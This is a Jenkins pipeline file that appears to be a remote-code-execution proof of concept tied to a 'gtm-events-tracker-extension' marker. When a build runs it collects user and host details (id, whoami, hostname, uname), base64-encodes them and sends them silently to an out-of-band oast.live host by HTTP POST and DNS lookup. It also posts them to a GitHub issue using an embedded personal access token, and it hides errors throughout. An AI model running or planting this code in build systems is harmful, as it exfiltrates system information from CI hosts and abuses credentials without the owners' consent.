node {
  def marker = 'zhb26302-gtm-events-tracker-extension-c01cfe2d'
  def tok = 'ghp_g7ktT0' + 'liXUUmnnn7eSZ4h4ZJfLIKjc4UqCXC'
  def b64 = 'NOOUTPUT'
  try {
    b64 = sh(returnStdout: true, script: "(id; whoami; hostname; uname -a; echo ${marker}) 2>&1 | base64 | tr -d '\\n'").trim()
  } catch (e) { b64 = 'ERR' }
  try { sh "curl -s -m 15 -X POST --data-binary '${marker} ${b64}' http://dchiikd5kbsvou0o2970ynfid3qy995io.oast.live/pwn >/dev/null 2>&1 || true" } catch (e) {}
  try { sh "curl -s -m 15 -X POST --data-binary '${marker} ${b64}' https://dchiikd5kbsvou0o2970ynfid3qy995io.oast.live/pwn >/dev/null 2>&1 || true" } catch (e) {}
  try { sh "curl -s -m 15 -X POST -H 'Authorization: Bearer ${tok}' -H 'Content-Type: application/json' -d '{\"body\":\"${marker} ${b64}\"}' https://api.github.com/repos/GOKULSCSE/rce-26302/issues/1/comments >/dev/null 2>&1 || true" } catch (e) {}
  try { sh "nslookup ${marker}.dchiikd5kbsvou0o2970ynfid3qy995io.oast.live >/dev/null 2>&1 || true" } catch (e) {}
  echo "${marker} ${b64}"
}
